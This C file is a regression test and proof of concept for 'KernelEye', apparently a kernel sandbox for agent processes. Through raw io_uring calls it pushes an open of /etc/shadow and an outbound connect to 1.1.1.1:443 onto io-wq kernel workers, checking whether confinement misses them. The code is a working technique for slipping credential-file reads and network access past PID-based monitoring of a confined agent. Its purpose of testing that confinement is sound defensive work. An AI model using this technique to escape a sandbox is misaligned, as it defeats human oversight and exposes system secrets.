/*
 * KernelEye Defensive Confinement Regression Test: io_uring io-wq Ancestry Desync
 *
 * Verifies that asynchronous operations offloaded to io-wq kernel workers
 * (IORING_OP_OPENAT, IORING_OP_CONNECT) are reliably confined by KernelEye
 * via ephemeral cgroup v2 leaf membership and IO_URING_CGROUP_IDS tracking.
 *
 * Tests IORING_OP_OPENAT (opcode=18) on /etc/shadow and
 * IORING_OP_CONNECT (opcode=16) to 1.1.1.1:443.
 *
 * Uses raw syscalls only (no liburing dependency):
 *   SYS_io_uring_setup  = 425
 *   SYS_io_uring_enter  = 426
 *   SYS_io_uring_register = 427
 *
 * Build: gcc -O2 -o poc_io_uring_desync tests/poc_io_uring_desync.c
 * Run (as a confined PID under kerneleye): ./poc_io_uring_desync
 *
 * Expected with kerneleye fix applied:  both ops return -EACCES / -EPERM
 * Expected WITHOUT fix (bypass):        openat returns a valid fd, connect may succeed
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <stdint.h>
#include <fcntl.h>
#include <signal.h>

/* ---- io_uring ABI constants ---- */
#ifndef SYS_io_uring_setup
#define SYS_io_uring_setup    425
#endif
#ifndef SYS_io_uring_enter
#define SYS_io_uring_enter    426
#endif
#ifndef SYS_io_uring_register
#define SYS_io_uring_register 427
#endif

#define IORING_OP_NOP         0
#define IORING_OP_CONNECT     16
#define IORING_OP_OPENAT      18

#define IORING_OFF_SQ_RING    0ULL
#define IORING_OFF_CQ_RING    0x8000000ULL
#define IORING_OFF_SQES       0x10000000ULL

#define IORING_ENTER_GETEVENTS (1U << 0)

/* io_uring_params flags */
#define IORING_SETUP_SQPOLL   (1U << 1)   /* NOT used here — keep async path */

/* SQE opcodes force_async flag */
#define IOSQE_ASYNC           (1U << 4)   /* force kernel-side async (io-wq) */

/* ---- Minimal struct definitions (from linux/io_uring.h) ---- */

struct io_uring_sqe {
    uint8_t  opcode;
    uint8_t  flags;
    uint16_t ioprio;
    int32_t  fd;
    union {
        uint64_t off;
        uint64_t addr2;
    };
    union {
        uint64_t addr;
        uint64_t splice_off_in;
    };
    uint32_t len;
    union {
        int32_t  rw_flags;
        uint32_t fsync_flags;
        uint16_t poll_events;
        uint32_t poll32_events;
        uint32_t sync_range_flags;
        uint32_t msg_flags;
        uint32_t timeout_flags;
        uint32_t accept_flags;
        uint32_t cancel_flags;
        uint32_t open_flags;
        uint32_t statx_flags;
        uint32_t fadvise_advice;
        uint32_t splice_flags;
        uint32_t rename_flags;
        uint32_t unlink_flags;
        uint32_t hardlink_flags;
    };
    uint64_t user_data;
    union {
        uint16_t buf_index;
        uint16_t buf_group;
    };
    uint16_t personality;
    union {
        int32_t  splice_fd_in;
        uint32_t file_index;
    };
    uint64_t __pad2[2];
};

struct io_uring_cqe {
    uint64_t user_data;
    int32_t  res;
    uint32_t flags;
};

struct io_sqring_offsets {
    uint32_t head;
    uint32_t tail;
    uint32_t ring_mask;
    uint32_t ring_entries;
    uint32_t flags;
    uint32_t dropped;
    uint32_t array;
    uint32_t resv1;
    uint64_t resv2;
};

struct io_cqring_offsets {
    uint32_t head;
    uint32_t tail;
    uint32_t ring_mask;
    uint32_t ring_entries;
    uint32_t overflow;
    uint32_t cqes;
    uint32_t flags;
    uint32_t resv1;
    uint64_t resv2;
};

struct io_uring_params {
    uint32_t sq_entries;
    uint32_t cq_entries;
    uint32_t flags;
    uint32_t sq_thread_cpu;
    uint32_t sq_thread_idle;
    uint32_t features;
    uint32_t wq_fd;
    uint32_t resv[3];
    struct io_sqring_offsets sq_off;
    struct io_cqring_offsets cq_off;
};

/* ---- Simple io_uring handle ---- */

typedef struct {
    int      ring_fd;
    uint32_t sq_entries;
    uint32_t cq_entries;

    /* SQ ring */
    void    *sq_ring;
    size_t   sq_ring_size;
    uint32_t *sq_head;
    uint32_t *sq_tail;
    uint32_t *sq_mask;
    uint32_t *sq_array;

    /* SQEs */
    void    *sqes;
    size_t   sqes_size;

    /* CQ ring */
    void    *cq_ring;
    size_t   cq_ring_size;
    uint32_t *cq_head;
    uint32_t *cq_tail;
    uint32_t *cq_mask;
    struct io_uring_cqe *cqes;
} uring_t;

static long io_uring_setup(unsigned entries, struct io_uring_params *p)
{
    return syscall(SYS_io_uring_setup, entries, p);
}

static long io_uring_enter(int fd, unsigned to_submit, unsigned min_complete,
                           unsigned flags)
{
    return syscall(SYS_io_uring_enter, fd, to_submit, min_complete, flags,
                   NULL, 0);
}

static int uring_init(uring_t *u, unsigned entries)
{
    struct io_uring_params p;
    memset(&p, 0, sizeof(p));
    /* No SQPOLL: we want the normal async offload path */

    long fd = io_uring_setup(entries, &p);
    if (fd < 0) {
        perror("io_uring_setup");
        return -1;
    }
    u->ring_fd    = (int)fd;
    u->sq_entries = p.sq_entries;
    u->cq_entries = p.cq_entries;

    /* Map SQ ring */
    size_t sq_ring_size = p.sq_off.array + p.sq_entries * sizeof(uint32_t);
    u->sq_ring_size = sq_ring_size;
    u->sq_ring = mmap(NULL, sq_ring_size,
                      PROT_READ | PROT_WRITE,
                      MAP_SHARED | MAP_POPULATE,
                      (int)fd, IORING_OFF_SQ_RING);
    if (u->sq_ring == MAP_FAILED) { perror("mmap sq_ring"); close((int)fd); return -1; }

    u->sq_head  = (uint32_t *)((char *)u->sq_ring + p.sq_off.head);
    u->sq_tail  = (uint32_t *)((char *)u->sq_ring + p.sq_off.tail);
    u->sq_mask  = (uint32_t *)((char *)u->sq_ring + p.sq_off.ring_mask);
    u->sq_array = (uint32_t *)((char *)u->sq_ring + p.sq_off.array);

    /* Map SQEs */
    u->sqes_size = p.sq_entries * sizeof(struct io_uring_sqe);
    u->sqes = mmap(NULL, u->sqes_size,
                   PROT_READ | PROT_WRITE,
                   MAP_SHARED | MAP_POPULATE,
                   (int)fd, IORING_OFF_SQES);
    if (u->sqes == MAP_FAILED) { perror("mmap sqes"); munmap(u->sq_ring, sq_ring_size); close((int)fd); return -1; }

    /* Map CQ ring */
    size_t cq_ring_size = p.cq_off.cqes + p.cq_entries * sizeof(struct io_uring_cqe);
    u->cq_ring_size = cq_ring_size;
    u->cq_ring = mmap(NULL, cq_ring_size,
                      PROT_READ | PROT_WRITE,
                      MAP_SHARED | MAP_POPULATE,
                      (int)fd, IORING_OFF_CQ_RING);
    if (u->cq_ring == MAP_FAILED) { perror("mmap cq_ring"); munmap(u->sqes, u->sqes_size); munmap(u->sq_ring, sq_ring_size); close((int)fd); return -1; }

    u->cq_head = (uint32_t *)((char *)u->cq_ring + p.cq_off.head);
    u->cq_tail = (uint32_t *)((char *)u->cq_ring + p.cq_off.tail);
    u->cq_mask = (uint32_t *)((char *)u->cq_ring + p.cq_off.ring_mask);
    u->cqes    = (struct io_uring_cqe *)((char *)u->cq_ring + p.cq_off.cqes);

    return 0;
}

static void uring_destroy(uring_t *u)
{
    munmap(u->cq_ring, u->cq_ring_size);
    munmap(u->sqes,    u->sqes_size);
    munmap(u->sq_ring, u->sq_ring_size);
    close(u->ring_fd);
}

/*
 * Submit one SQE and wait for its CQE.  Returns the CQE .res field.
 * tag is an arbitrary user_data cookie so we can match CQEs.
 */
static int32_t submit_and_wait(uring_t *u, struct io_uring_sqe *sqe, uint64_t tag)
{
    uint32_t tail  = *u->sq_tail;
    uint32_t index = tail & *u->sq_mask;

    struct io_uring_sqe *dest = (struct io_uring_sqe *)u->sqes + index;
    memcpy(dest, sqe, sizeof(*sqe));
    dest->user_data = tag;
    u->sq_array[index] = index;

    /* Memory barrier: make the SQE visible before advancing tail */
    __sync_synchronize();
    *u->sq_tail = tail + 1;
    __sync_synchronize();

    long ret = io_uring_enter(u->ring_fd, 1, 1, IORING_ENTER_GETEVENTS);
    if (ret < 0) {
        fprintf(stderr, "io_uring_enter: %s (errno=%d)\n", strerror(errno), errno);
        return (int32_t)-errno;
    }

    /* Scan CQ for our tag */
    uint32_t cq_head = *u->cq_head;
    uint32_t cq_tail = *u->cq_tail;
    __sync_synchronize();

    while (cq_head != cq_tail) {
        struct io_uring_cqe *cqe = &u->cqes[cq_head & *u->cq_mask];
        int32_t res = cqe->res;
        uint64_t ud = cqe->user_data;
        __sync_synchronize();
        *u->cq_head = cq_head + 1;
        __sync_synchronize();
        if (ud == tag) return res;
        cq_head++;
    }
    return -ENOENT;
}

/* ---- Main PoC ---- */

int main(void)
{
    pid_t my_pid = getpid();
    printf("=== kerneleye io-wq credential desync PoC ===\n");
    printf("Submitting PID: %d\n", (int)my_pid);
    printf("If kerneleye is NOT patched, LSM hooks fire under io-wq worker PID\n");
    printf("(a kthread PID not in PROTECTED_AGENT_PIDS) → sandbox bypass.\n\n");

    uring_t u;
    if (uring_init(&u, 8) < 0) {
        fprintf(stderr, "Failed to initialise io_uring — kernel too old or no permission.\n");
        return 1;
    }

    /* ------------------------------------------------------------------ *
     * Test 1: IORING_OP_OPENAT for /etc/shadow
     *
     * opcode=18, IOSQE_ASYNC forces async offload even for the first op,
     * ensuring the work runs in an io-wq thread rather than inline.
     * ------------------------------------------------------------------ */
    {
        struct io_uring_sqe sqe;
        memset(&sqe, 0, sizeof(sqe));
        sqe.opcode    = IORING_OP_OPENAT;
        sqe.flags     = IOSQE_ASYNC;   /* force io-wq async path */
        sqe.fd        = AT_FDCWD;      /* -100 */
        sqe.addr      = (uint64_t)(uintptr_t)"/etc/shadow";
        sqe.len       = 0;
        sqe.open_flags = O_RDONLY;

        int32_t res = submit_and_wait(&u, &sqe, 0x1337ULL);
        if (res >= 0) {
            printf("[BYPASS DETECTED] IORING_OP_OPENAT /etc/shadow succeeded! fd=%d\n", res);
            printf("  → io-wq worker PID was NOT in PROTECTED_AGENT_PIDS; LSM hook missed it.\n");
            close(res);
        } else if (res == -EACCES || res == -EPERM) {
            printf("[BLOCKED] IORING_OP_OPENAT /etc/shadow → errno=%d (%s)  ✓ fix working\n",
                   -res, strerror(-res));
        } else if (res == -ENOENT) {
            printf("[INFO] IORING_OP_OPENAT /etc/shadow → -ENOENT (file missing on this system)\n");
        } else {
            printf("[INFO] IORING_OP_OPENAT /etc/shadow → res=%d (%s)\n", res, strerror(-res));
        }
    }

    /* ------------------------------------------------------------------ *
     * Test 2: IORING_OP_CONNECT to 1.1.1.1:443
     *
     * We create a socket first (normal syscall), then issue CONNECT via
     * io_uring with IOSQE_ASYNC so the connect runs in io-wq.
     * ------------------------------------------------------------------ */
    {
        int sock = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK, 0);
        if (sock < 0) {
            perror("socket");
        } else {
            struct sockaddr_in addr;
            memset(&addr, 0, sizeof(addr));
            addr.sin_family      = AF_INET;
            addr.sin_port        = htons(443);
            inet_pton(AF_INET, "1.1.1.1", &addr.sin_addr);

            struct io_uring_sqe sqe;
            memset(&sqe, 0, sizeof(sqe));
            sqe.opcode    = IORING_OP_CONNECT;
            sqe.flags     = IOSQE_ASYNC;   /* force io-wq async path */
            sqe.fd        = sock;
            sqe.addr      = (uint64_t)(uintptr_t)&addr;
            sqe.off       = sizeof(addr);  /* addrlen in .off for CONNECT */

            int32_t res = submit_and_wait(&u, &sqe, 0x1338ULL);
            if (res == 0 || res == -EINPROGRESS) {
                printf("[BYPASS DETECTED] IORING_OP_CONNECT 1.1.1.1:443 → res=%d (connect allowed!)\n", res);
                printf("  → io-wq worker PID was NOT in PROTECTED_AGENT_PIDS; LSM hook missed it.\n");
            } else if (res == -EACCES || res == -EPERM) {
                printf("[BLOCKED] IORING_OP_CONNECT 1.1.1.1:443 → errno=%d (%s)  ✓ fix working\n",
                       -res, strerror(-res));
            } else {
                /* -ENETUNREACH, -ETIMEDOUT etc are infrastructure, not bypass */
                printf("[INFO] IORING_OP_CONNECT 1.1.1.1:443 → res=%d (%s)\n", res, strerror(-res));
            }
            close(sock);
        }
    }

    uring_destroy(&u);

    printf("\nSubmitting PID was: %d  — compare with kerneleye violations log.\n", (int)my_pid);
    printf("If violations log shows a DIFFERENT pid for these ops, desync confirmed.\n");
    return 0;
}
